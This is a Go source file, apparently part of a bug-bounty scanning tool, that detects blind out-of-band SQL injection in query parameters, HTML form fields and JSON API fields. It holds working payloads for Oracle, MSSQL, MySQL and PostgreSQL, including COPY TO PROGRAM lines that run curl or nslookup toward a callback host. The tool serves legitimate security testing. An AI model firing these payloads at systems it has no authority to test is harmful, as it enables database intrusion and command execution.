package blindsqli

import (
	"bytes"
	"context"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"strings"

	"bbtool/internal/htmlform"
	"bbtool/internal/modules/apischema"
	"bbtool/internal/oob"
	"bbtool/internal/rawreq"
)

// oobSQLiTemplates are the documented out-of-band SQL injection payloads
// across the major DBMS engines (PortSwigger's own "SQL injection with
// out-of-band interaction" cheat-sheet shapes). %s is the real callback
// host; a literal percent in a payload is written %% so Sprintf leaves
// it intact. Each is an independent guess fired in turn: we do not know
// the backend engine or the exact injection context up front, so every
// engine's technique and a few breakout contexts are all attempted, and
// the single real OOB interaction (or none) is the only arbiter.
var oobSQLiTemplates = []string{
	// --- Oracle: extractvalue/XMLType SYSTEM-entity fetch (DNS+HTTP) ---
	`'||(SELECT extractvalue(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY %% remote SYSTEM "http://%s/"> %%remote;]>'),'/l') FROM dual)||'`,
	`' UNION SELECT extractvalue(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY %% remote SYSTEM "http://%s/"> %%remote;]>'),'/l') FROM dual--`,
	` UNION SELECT extractvalue(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY %% remote SYSTEM "http://%s/"> %%remote;]>'),'/l') FROM dual--`,
	// --- Oracle: UTL_INADDR DNS lookup ---
	`'||(SELECT UTL_INADDR.get_host_address('%s'))||'`,
	// --- Microsoft SQL Server: xp_dirtree UNC path (DNS+SMB) ---
	`'; exec master..xp_dirtree '\\%s\a';--`,
	`1; exec master..xp_dirtree '\\%s\a';--`,
	`'+exec('master..xp_dirtree ''\\%s\a''')+'`,
	// --- MySQL: LOAD_FILE on a UNC path (Windows targets) ---
	`' UNION SELECT LOAD_FILE('\\\\%s\\a')-- -`,
	`1 UNION SELECT LOAD_FILE('\\\\%s\\a')-- -`,
	// --- PostgreSQL: COPY ... TO PROGRAM shell egress ---
	`'; COPY (SELECT '') TO PROGRAM 'nslookup %s';--`,
	`'; COPY (SELECT '') TO PROGRAM 'curl http://%s/';--`,
}

// OOBFetcher sends one request with the probe payload placed at the
// injection point the caller owns, returning the raw request for a
// finding. The body/status are irrelevant to an OOB check (the proof is
// the asynchronous callback), so only the raw request is used.
type OOBFetcher func(ctx context.Context, payload string) (rawReq string, err error)

// testOOBSQLi fires every OOB template through get, embedding the
// confirmer's fresh callback host, and reports a Finding only when a
// REAL interaction is observed -- never a timing guess, never reflected
// content. Mirrors cmdinjection.testBlindOOB exactly. Only ever runs
// when a confirmer is configured.
func testOOBSQLi(ctx context.Context, label, findingURL string, get OOBFetcher, confirmer oob.Confirmer, onAttempt func(string)) *Finding {
	if confirmer == nil {
		return nil
	}
	var usedPayload, rawReq string
	confirmed, detail, err := confirmer.Confirm(ctx, func(host string) error {
		for _, tmpl := range oobSQLiTemplates {
			if ctx.Err() != nil {
				return ctx.Err()
			}
			payload := fmt.Sprintf(tmpl, host)
			usedPayload = payload
			if onAttempt != nil {
				onAttempt("trying OOB SQL injection payload at " + label)
			}
			if rr, gerr := get(ctx, payload); gerr == nil && rr != "" {
				rawReq = rr
			}
		}
		return nil
	})
	if err != nil || !confirmed {
		return nil
	}
	return &Finding{
		Title:    "Out-of-band SQL injection confirmed in " + label + " via real OOB callback",
		Severity: "critical", Exploited: true,
		Description: fmt.Sprintf("A value placed in %s containing a database out-of-band payload (an Oracle XMLType/UTL_INADDR fetch, "+
			"an MSSQL xp_dirtree UNC lookup, a MySQL LOAD_FILE, or a PostgreSQL COPY ... TO PROGRAM) caused the database server to "+
			"make a real outbound request to an external, attacker-controlled host -- confirmed via an actual observed interaction, "+
			"not a timing guess or reflected content. This proves the parameter is injected into a SQL query unsanitized even though "+
			"no query result or error is ever visible in the response (a fully blind, out-of-band SQL injection).\n\nReal OOB "+
			"interaction: %s", label, detail),
		Evidence: fmt.Sprintf("%s -> real OOB interaction: %s", usedPayload, detail),
		URL:      findingURL, RawRequest: rawReq,
	}
}

// TestOOB discovers injection points on a page (query parameters and
// HTML <form> fields) and runs the out-of-band SQL injection technique
// on each, using the supplied confirmer. It is a no-op when confirmer is
// nil (no OOB provider configured), exactly like every other OOB check.
// Kept separate from Test so the always-on error/boolean/time-based
// techniques never depend on OOB infrastructure.
func TestOOB(ctx context.Context, client *http.Client, pageURL, body string, confirmer oob.Confirmer, onAttempt func(string)) []Finding {
	if confirmer == nil || client == nil {
		return nil
	}
	u, err := url.Parse(pageURL)
	if err != nil {
		return nil
	}
	var out []Finding

	// Query parameters.
	for name := range u.Query() {
		if ctx.Err() != nil {
			return out
		}
		get := func(ctx context.Context, payload string) (string, error) {
			vals := url.Values{}
			for k, vs := range u.Query() {
				vals[k] = append([]string(nil), vs...)
			}
			vals.Set(name, payload)
			tu := *u
			tu.RawQuery = vals.Encode()
			return doOOB(ctx, client, http.MethodGet, tu.String(), "")
		}
		if f := testOOBSQLi(ctx, "query parameter "+name, pageURL, get, confirmer, onAttempt); f != nil {
			out = append(out, *f)
		}
	}

	// Form fields.
	for _, form := range htmlform.Parse(body) {
		actionURL, err := form.ResolveAction(pageURL)
		if err != nil {
			continue
		}
		baseline := map[string]string{}
		var targets []string
		for _, in := range form.Inputs {
			if in.Name == "" || in.Type == "submit" || in.Type == "button" || in.Type == "file" {
				continue
			}
			baseline[in.Name] = in.SyntheticValue()
			if in.IsCredentialField() {
				continue
			}
			targets = append(targets, in.Name)
		}
		if name, value, ok := form.SubmitFieldValue(); ok {
			baseline[name] = value
		}
		method := strings.ToUpper(form.Method)
		if method == "" {
			method = http.MethodGet
		}
		for _, name := range targets {
			if ctx.Err() != nil {
				return out
			}
			nm := name
			get := func(ctx context.Context, payload string) (string, error) {
				vals := url.Values{}
				for k, v := range baseline {
					vals.Set(k, v)
				}
				vals.Set(nm, payload)
				if method == http.MethodPost {
					return doOOB(ctx, client, http.MethodPost, actionURL, vals.Encode())
				}
				au, perr := url.Parse(actionURL)
				if perr != nil {
					return "", perr
				}
				au.RawQuery = vals.Encode()
				return doOOB(ctx, client, http.MethodGet, au.String(), "")
			}
			if f := testOOBSQLi(ctx, "form field "+nm, actionURL, get, confirmer, onAttempt); f != nil {
				out = append(out, *f)
			}
		}
	}
	return out
}

// TestOOBAPIEndpoint runs the out-of-band SQL injection technique
// against a JSON/REST API endpoint's body fields and query parameters --
// the surface TestOOB (HTML pages + forms) never reaches, and where a
// fully-blind API (a POST that returns only 200/204, no result, no
// error) is the exact case OOB is for. No-op without a confirmer, like
// TestOOB. A GET endpoint is skipped (its query string already flows
// through TestOOB via the ordinary crawl).
func TestOOBAPIEndpoint(ctx context.Context, client *http.Client, baseURL string, ep apischema.Endpoint, confirmer oob.Confirmer, onAttempt func(string)) []Finding {
	if confirmer == nil || client == nil {
		return nil
	}
	fullURL, err := apischema.ResolveURL(baseURL, ep)
	if err != nil {
		return nil
	}
	method := strings.ToUpper(strings.TrimSpace(ep.Method))
	if method == "" || method == http.MethodGet {
		return nil
	}
	queryNames, bodyNames, baselineQuery, baselineBody := apischema.BaselineParams(ep)

	mkGet := func(kind, name string) OOBFetcher {
		return func(ctx context.Context, payload string) (string, error) {
			u, perr := url.Parse(fullURL)
			if perr != nil {
				return "", perr
			}
			if len(baselineQuery) > 0 || kind == "query" {
				vals := url.Values{}
				for k, v := range baselineQuery {
					vals.Set(k, v)
				}
				if kind == "query" {
					vals.Set(name, payload)
				}
				u.RawQuery = vals.Encode()
			}
			var body string
			if len(baselineBody) > 0 || kind == "body" {
				fields := make(map[string]string, len(baselineBody)+1)
				for k, v := range baselineBody {
					fields[k] = v
				}
				if kind == "body" {
					fields[name] = payload
				}
				raw, jerr := json.Marshal(fields)
				if jerr != nil {
					return "", jerr
				}
				body = string(raw)
			}
			return doOOBJSON(ctx, client, method, u.String(), body)
		}
	}

	var out []Finding
	for _, name := range queryNames {
		if ctx.Err() != nil {
			return out
		}
		if f := testOOBSQLi(ctx, "API query parameter "+name, fullURL, mkGet("query", name), confirmer, onAttempt); f != nil {
			out = append(out, *f)
		}
	}
	for _, name := range bodyNames {
		if ctx.Err() != nil {
			return out
		}
		if f := testOOBSQLi(ctx, "API JSON field "+name, fullURL, mkGet("body", name), confirmer, onAttempt); f != nil {
			out = append(out, *f)
		}
	}
	return out
}

func doOOBJSON(ctx context.Context, client *http.Client, method, target, body string) (string, error) {
	var reqBody io.Reader
	if body != "" {
		reqBody = bytes.NewReader([]byte(body))
	}
	req, err := http.NewRequestWithContext(ctx, method, target, reqBody)
	if err != nil {
		return "", err
	}
	if body != "" {
		req.Header.Set("Content-Type", "application/json")
	}
	raw := rawreq.Capture(req)
	resp, err := client.Do(req)
	if err != nil {
		return raw, err
	}
	defer resp.Body.Close()
	_, _ = io.Copy(io.Discard, io.LimitReader(resp.Body, 1<<16))
	return raw, nil
}

func doOOB(ctx context.Context, client *http.Client, method, target, body string) (string, error) {
	var reqBody io.Reader
	if body != "" {
		reqBody = strings.NewReader(body)
	}
	req, err := http.NewRequestWithContext(ctx, method, target, reqBody)
	if err != nil {
		return "", err
	}
	if body != "" {
		req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	}
	raw := rawreq.Capture(req)
	resp, err := client.Do(req)
	if err != nil {
		return raw, err
	}
	defer resp.Body.Close()
	_, _ = io.Copy(io.Discard, io.LimitReader(resp.Body, 1<<16))
	return raw, nil
}
